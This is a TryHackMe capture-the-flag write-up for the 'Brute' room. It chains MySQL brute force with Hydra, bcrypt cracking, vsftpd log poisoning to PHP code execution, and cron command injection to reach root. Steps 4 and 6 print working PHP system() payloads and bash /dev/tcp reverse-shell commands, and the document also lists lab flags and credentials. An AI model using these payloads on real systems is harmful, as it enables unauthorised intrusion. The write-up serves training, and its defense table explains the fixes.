---
tags:
  - CTF
  - TryHackMe
  - writeup
  - hydra
  - mysql
  - bcrypt
  - hashcat
  - log-poisoning
  - vsftpd-log-poisoning
  - lfi
  - rce
  - command-injection
  - cron-abuse
  - password-reuse
  - process-args-leak
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-04-25
status: Pwned ✅
flags:
  user: THM{PoI$0n_tH@t_L0g}
  root: THM{C0mm@nD_Inj3cT1on_4_D@_BruT3}
---

# Brute — TryHackMe

## Summary

Brute is a Linux box that chains five distinct techniques into a coherent narrative built around its name. Initial enumeration reveals the room's misdirection: the obvious-looking web login form on TCP/80 is a decoy, and the real brute-force opportunity is the exposed MySQL service on TCP/3306, where `root:rockyou` is a single-shot Hydra hit. The MySQL `website` database contains a single user, `Adrian`, with a bcrypt-hashed password (`$2y$10$...`) cracked to `tigger`. Authenticated to the webapp as Adrian, a single button reads `/var/log/vsftpd.log` and includes its contents — a vsftpd-log-poisoning + LFI primitive that yields RCE as `www-data` after injecting PHP via the FTP USER field. From there, a `.reminder` file reveals Adrian's SSH password (`theettubrute!`) through a Shakespearean wordplay puzzle. Privilege escalation comes via a root cron job running `/root/check_in.sh`, which performs `sh -c "echo $line"` against a user-writable file — an unquoted variable in a doubly-evaluated shell context yields command injection and a root reverse shell.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{PoI$0n_tH@t_L0g}` |
| Root flag | `THM{C0mm@nD_Inj3cT1on_4_D@_BruT3}` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "<TARGET_IP> brute.thm" | sudo tee -a /etc/hosts

# Full TCP scan
nmap -sV -sC -p- --min-rate 5000 brute.thm
# 21/tcp   vsftpd 3.0.5
# 22/tcp   OpenSSH 8.2p1 (Ubuntu 20.04)
# 80/tcp   Apache 2.4.41 - PHP login form
# 3306/tcp MySQL 8.0.41 - exposed externally (suspicious)
```

Anonymous FTP was rejected (530). The web login on TCP/80 looks like a candidate for brute force — the form action posts to `/index.php` with `username` and `password` fields and returns a generic "Invalid username or password." message regardless of which fields are wrong. Username enumeration is not possible against the form (verified by ffuf with same-length usernames against the same response baseline).

> [!warning]
> **Don't anchor on the room's obvious surface**
> The room is named "Brute" and presents a login form. The natural assumption is to throw Hydra at the form. The actual brute-force target is MySQL — a service that real-world admins never expose externally. The form is a decoy designed to consume time while the real target sits open on TCP/3306.

---

## Step 1 — MySQL Brute Force on Exposed TCP/3306

A network-exposed MySQL is a major red flag in any CTF. Hydra against `root` with rockyou hits in seconds:

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://<TARGET_IP>:3306
# [3306][mysql] host: <TARGET>   login: root   password: rockyou
```

Connect with TLS disabled (the modern client refuses self-signed certs by default):

```bash
mysql -h <TARGET_IP> -u root -prockyou --ssl=0
```

```sql
SHOW DATABASES;
-- website  <-- the target

USE website;
SHOW TABLES;
SELECT * FROM users;
-- id=1, username=Adrian, password=$2y$10$tLzQuuQ.h6zBuX8dV83zmu9pFlGt3EF9gQO4aJ8KdnSYxz0SKn4we
```

> [!tip]
> **MySQL exposed to a CTF network = brute-force the root user**
> When a CTF box exposes MySQL externally, it's almost always brute-forceable on `root` with a top-1000 password list. Real production systems bind MySQL to localhost; visible 3306 is a strong signal of an intended attack path. Always run a quick `hydra -l root` check before investing time in web-form brute force.

---

## Step 2 — Crack the bcrypt Hash

Bcrypt (`$2y$10$...`) is intentionally slow, but rockyou is a small enough search space that even modest hardware finishes in minutes. CTF passwords are almost always in the top 100k.

```bash
echo '$2y$10$tLzQuuQ.h6zBuX8dV83zmu9pFlGt3EF9gQO4aJ8KdnSYxz0SKn4we' > hash.txt
hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/rockyou.txt -O
# Adrian:tigger
```

> [!note]
> **Mode 3200 for bcrypt; the `$2y$` prefix is the giveaway**
> Bcrypt variants `$2a$`, `$2b$`, `$2x$`, and `$2y$` are all hashcat mode 3200. The number after `$10$` is the cost factor (2^10 = 1024 iterations per guess). Adjust GPU expectations accordingly: bcrypt at cost 10 runs at roughly 10k–30k h/s on consumer GPUs, so plan for minutes not seconds.

---

## Step 3 — Authenticated Web Foothold

Login as `Adrian:tigger` lands on `welcome.php`, which displays a single button:

```html
<h1>Welcome back Adrian, Your log file is ready for viewing.</h1>
<form action="" method="post">
    <input type="submit" name="log" value="Log">
</form>
```

Clicking "Log" dumps `/var/log/vsftpd.log` into the page response inline. The `[anonymous] FAIL LOGIN` entries were created by earlier FTP probes, confirming the file is vsftpd's log — not Apache's. Critically, since `Adrian` was not a system user but had appeared in vsftpd FAIL LOGIN entries from earlier credential testing, the page is including content that contains attacker-influenced strings.

```bash
# Login and capture session
curl -s -c /tmp/jar.txt -X POST http://brute.thm/index.php \
  -d "username=Adrian&password=tigger" -L -o /dev/null

# View the log
curl -s -b /tmp/jar.txt -X POST http://brute.thm/welcome.php \
  -d "log=Log" | head -50
```

---

## Step 4 — Log Poisoning via vsftpd USER Field → RCE

vsftpd logs the value of the `USER` command on any FAIL LOGIN, regardless of whether the username is valid. By submitting a PHP payload as the username, a string like `<?php system($_GET['c']); ?>` lands directly in `/var/log/vsftpd.log`. If `welcome.php` reads the log via PHP's `include()` — rather than `file_get_contents()` — the PHP inside the log is **executed** when the page loads.

The standard `ftp` client validates input and rejects characters like `<` and `?` in usernames. Bypass it with raw netcat:

```bash
# Poison the log
(echo "USER <?php system(\$_GET[0]); ?>"; sleep 1; \
 echo "PASS x"; sleep 1; \
 echo "QUIT") | nc <TARGET_IP> 21

# Re-auth in case the session expired
curl -s -c /tmp/jar.txt -X POST http://brute.thm/index.php \
  -d "username=Adrian&password=tigger" -L -o /dev/null

# Trigger RCE - the c=id parameter is consumed by the executed payload
curl -s -b /tmp/jar.txt -X POST "http://brute.thm/welcome.php?0=id" \
  -d "log=Log" | grep -E 'uid='
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Reverse shell:**

```bash
# Listener
nc -lvnp 4445

# Use base64 to avoid quoting issues with the IP and special chars
B64=$(echo -n "bash -i >& /dev/tcp/<YOUR_IP>/4445 0>&1" | base64 -w0)

(echo "USER <?php system('echo $B64 | base64 -d | bash'); ?>"; \
 sleep 1; echo "PASS x"; sleep 1; echo "QUIT") | nc <TARGET_IP> 21

# Trigger
curl -s -b /tmp/jar.txt -X POST http://brute.thm/welcome.php -d "log=Log"
```

> [!important]
> **Log poisoning needs `include()`, not `file_get_contents()`**
> The vulnerability isn't that the log is readable — it's that PHP **interprets** its contents. If `welcome.php` had used `file_get_contents()` and `echo`'d the result, the payload would render as inert text in the browser. The bug is `include('/var/log/vsftpd.log')` (or equivalent), which treats the file as PHP source. Identify which is in use by injecting a benign payload first and checking whether `<?php phpinfo(); ?>` renders the info page or appears as text.

---

## Step 5 — Adrian's Password from the `.reminder` File

`www-data` lacks read access to Adrian's `user.txt` (mode 640, owner adrian). But a world-readable `.reminder` file in Adrian's home contains a password mnemonic:

```
Rules:
best of 64
+ exclamation
ettubrute
```

The puzzle is Shakespearean wordplay: *"Et tu, Brute?"* (Caesar to Brutus) → "the" + `ettubrute` + `!` → **`theettubrute!`**. The "best of 64" reference is a red herring or an oblique reference to hashcat's `best64.rule`; trying the literal interpretation worked first.

```bash
# In the www-data shell:
su adrian
# Password: theettubrute!

cat ~/user.txt
# THM{PoI$0n_tH@t_L0g}
```

> [!tip]
> **`.reminder`, `notes.txt`, `.password-reset` and similar files are CTF staples**
> When privesc is blocked by file permissions, scan world-readable files in the target user's home for password hints. Common files: `.reminder`, `.notes`, `.bash_history`, `.viminfo`, `.lesshst`, `.recently-used`, `.local/share/recently-used.xbel`. Also check `.bashrc` and `.profile` for aliased commands that leak paths or creds.

---

## Step 6 — Privesc via `check_in.sh` Command Injection

`adrian` has no sudo access. pspy reveals two interesting cron behaviors as root:

```
UID=0  | /bin/sh -c /usr/bin/bash /root/check_in.sh
UID=0  | /usr/bin/mysql -h localhost -u root -pSuperSqlP@ss3 -e flush hosts;
UID=0  | /usr/bin/sh -c echo Punched in at 03:32   <-- many of these per cycle
UID=0  | /usr/bin/bash /root/check_in.sh           <-- multiple subshells
```

**Side observation:** the MySQL root password (`SuperSqlP@ss3`) is exposed in `/proc/<pid>/cmdline` because the cron entry passes `-pPASSWORD` on the command line. This is a classic information disclosure — any user with shell access can read it. Useful for documentation but not the actual privesc path.

The privesc path is `check_in.sh`, which can be read once root after the box is owned:

```bash
cat /root/check_in.sh
#!/bin/sh
while read line;
do
  /usr/bin/sh -c "echo $line";
done < /home/adrian/punch_in
```

The variable `$line` is **unquoted** inside `sh -c "echo $line"`. When `sh -c` parses its argument string, command substitution (`$(...)` or backticks) inside `$line` triggers re-evaluation — code execution as the user running the script (root). And `/home/adrian/punch_in` is owned by adrian:adrian (mode 660), so adrian controls its contents.

**Exploit:**

```bash
# Listener on Kali
nc -lvnp 4446

# As adrian: append a command-substitution payload
echo '$(bash -c "bash -i >& /dev/tcp/<YOUR_IP>/4446 0>&1")' >> ~/punch_in
```

Wait one minute. On the next cron tick, `check_in.sh` reads each line of `punch_in`, including the new one, and runs `sh -c "echo $(bash -c '...')"`. The command substitution executes the reverse-shell payload as root before `echo` ever runs.

```bash
# In the rootbash session:
id
# uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
# THM{C0mm@nD_Inj3cT1on_4_D@_BruT3}
```

> [!warning]
> **`sh -c "echo $var"` re-evaluates the string**
> The double quotes prevent word splitting but **don't** prevent command substitution. When `sh -c` is invoked, it parses its argument as a shell command — and that parsing includes expanding `$(...)`. The fix is either to quote the variable on the inside (`sh -c "echo \"\$line\""`) or to skip `sh -c` entirely and just use `echo "$line"`. This is the same class of bug as the unquoted-variable issue in `xargs sh -c`, `find -exec sh -c`, and `eval` patterns.

---

## Attack Chain Summary

```
TCP/3306 MySQL exposed → hydra root:rockyou
  → website.users → bcrypt $2y$ for Adrian
  → hashcat mode 3200 → Adrian:tigger
  → web login → welcome.php displays /var/log/vsftpd.log via include()
  → poison vsftpd log via FTP USER field with PHP payload
  → trigger via clicking Log → RCE as www-data → reverse shell
  → /home/adrian/.reminder → "the" + "ettubrute" + "!" puzzle
  → su adrian (theettubrute!) → user.txt
  → pspy reveals /root/check_in.sh runs as root every minute
  → check_in.sh: sh -c "echo $line" against user-writable punch_in
  → echo '$(bash -c "rev shell")' >> ~/punch_in
  → next cron tick → root reverse shell → root.txt
```

**Decoys (do not pursue):**
- The web login form on `/index.php` (no username enumeration; brute force here is much slower than MySQL)
- `welcome.php → login.php` redirect (login.php returns 404; dead path)
- `config.php` returning 200 size 0 (it's just a PHP file with no echoes; readable post-RCE but only contains MySQL creds we already have)
- "best of 64" in `.reminder` (the literal `theettubrute!` works without rule-mutation)

---

## Key Concepts

**Decoy services in CTF design.** When a box is named "Brute" and presents a login form, the obvious attack is web brute force. Both the form's lack of username enumeration and the network-exposed MySQL are clues that the intended target is elsewhere. Production-realistic instinct says any externally-bound MySQL on a CTF is the actual brute-force target — admins never expose `root@%` deliberately, so its presence is a deliberate design choice. Evaluate which exposed service is most out-of-place for a hardened deployment, and start there.

**vsftpd log poisoning chain.** vsftpd writes the username from the USER FTP command into its log file on any FAIL LOGIN, with no input sanitization. Combined with a webapp that `include()`'s the log (rather than reading it as text), this gives unauthenticated PHP code execution. The chain has three components: (1) attacker-controllable string lands in a server-side file, (2) that file is processed by an interpreter at request time, (3) the interpreter executes attacker logic. The same chain applies to Apache `access.log` poisoning via User-Agent header, mail log poisoning via crafted email addresses, and many other "feed input through a logged channel" patterns.

**Bcrypt cost factors and offline cracking economics.** Bcrypt's `$10$` means 2^10 = 1024 internal iterations. On a consumer GPU like an RTX 4090, this caps the rate at roughly 10k–30k guesses per second — orders of magnitude slower than MD5 or unsalted SHA. For CTF rooms this is fine because the password is in rockyou's top tens of thousands; for real engagements it forces strategic wordlist selection or rule-based attacks rather than full enumeration. Always factor this into "how long should I let this run before I assume my approach is wrong?"

**Process argument disclosure.** Anything passed on the command line of a process becomes visible in `/proc/<pid>/cmdline` to other users on the same host. The `mysql -pPASSWORD` invocation in this room's root crontab exposes `SuperSqlP@ss3` to any user with shell access. The fix is to use `~/.my.cnf` (mode 600) with credentials, or to read passwords from a file via `--defaults-extra-file=`. This applies broadly to any tool that takes secrets as argv: `curl -u user:pass`, `psql -W`, `wpscan --password`, etc.

**Unquoted variables in `sh -c` strings.** Bash and sh treat double-quoted strings as containing live command substitution: `sh -c "echo $line"` will expand `$(...)` and backticks inside `$line` at the moment `sh -c` parses its argument. The intuition that "double quotes prevent expansion" is half-right — they prevent word-splitting and pathname expansion, but command substitution still fires. This is a recurring bug pattern in cron scripts, `find -exec sh -c`, `xargs sh -c`, and any `eval`-adjacent construct. Defensively, prefer constructs that pass the variable as an argument: `sh -c 'echo "$1"' _ "$line"`.

**Cron + user-writable input files.** Any root-cron script that reads a user-writable file is a potential privesc — even if the script "only" echoes the contents. The vulnerability isn't in what the script intends to do; it's in the parsing layer between input and output. Auditing for this pattern means listing root cron entries, tracing each script's data flow, and asking whether any user-controlled bytes ever reach a shell evaluation context.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Bind MySQL to `127.0.0.1` (not `0.0.0.0`) | External brute force against `root@%` |
| Use `~/.my.cnf` for cron MySQL invocations | Password disclosure via `/proc/<pid>/cmdline` |
| Configure vsftpd with `tcp_wrappers` and rate-limit FAIL LOGIN | Log flooding and log injection |
| Webapp reads logs with `file_get_contents()` + `htmlspecialchars()` | Log poisoning to RCE chain |
| Use bcrypt cost ≥ 12 for password storage | Reduces offline cracking feasibility |
| Quote all variables in shell scripts: `sh -c 'echo "$1"' _ "$line"` | Command injection via unquoted expansion |
| Audit root cron scripts for user-writable inputs | Cron-based privesc patterns |
| Disable `.bash_history` symlinks to `/dev/null` (or accept this is a defender's choice) | Forensic visibility tradeoff — present in this box |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Initial port and service discovery |
| `hydra` | MySQL credential brute force (works reliably for this protocol) |
| `mysql --ssl=0` | Connect to MySQL with TLS disabled (modern client default issue) |
| `hashcat -m 3200` | bcrypt cracking |
| `nc` (netcat raw FTP) | Bypass FTP client validation to inject special chars in USER field |
| `curl` (with cookie jar) | Authenticated web requests for log poisoning trigger |
| `pspy64` | Detect root cron firing as different UID |

---

## Lessons Learned

1. **Audit every exposed service's normalcy before brute-forcing the loud one.** A CTF named "Brute" with an exposed MySQL is telling you the intended brute target is the database, not the web form. In real engagements, the same heuristic applies — externally-bound databases, message queues, and admin panels are higher-leverage than user-facing forms.
2. **Hydra has display bugs but works correctly for non-HTTP protocols.** Spending time fighting Hydra's HTTP-form output is wasted effort; for HTTP forms, write a 30-line Python script with content-based detection. For SSH, MySQL, FTP, and RDP, Hydra's output is reliable and the right tool.
3. **Distinguish `include()` from `file_get_contents()` via test payloads.** Before crafting a complex log-poisoning payload, send a benign `<?php phpinfo(); ?>` and check whether the output renders as PHP info or appears as literal text. This single test confirms whether the chain is exploitable.
4. **Always read root scripts post-exploitation.** Even after rooting the box, reading `/root/*.sh` reveals the exact mechanism — useful for the writeup, useful for pattern-matching in future engagements, and useful for understanding which fix would have prevented the chain.
5. **Process argument disclosure is a side channel worth grepping for.** Once you have any local shell, `ps -ef --forest` and `cat /proc/*/cmdline` can leak credentials that aren't in any config file. CTF rooms surface this through cron entries; real systems surface it through scheduled tasks, systemd unit ExecStart= lines, and Docker run commands.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service fingerprinting |
| `hydra` | MySQL brute force on exposed TCP/3306 |
| `mysql` | Database client |
| `hashcat` | bcrypt offline cracking |
| `gobuster` / `ffuf` | Web content discovery (confirmed no hidden paths) |
| `curl` | Authenticated session-based web requests |
| `nc` | Raw FTP injection and reverse shell listener |
| `pspy64` | Process activity monitoring for root cron |
| `python3` | Custom HTTP form brute-forcer (replaces unreliable Hydra HTTP output) |

---

*TryHackMe — Brute | Pwned*
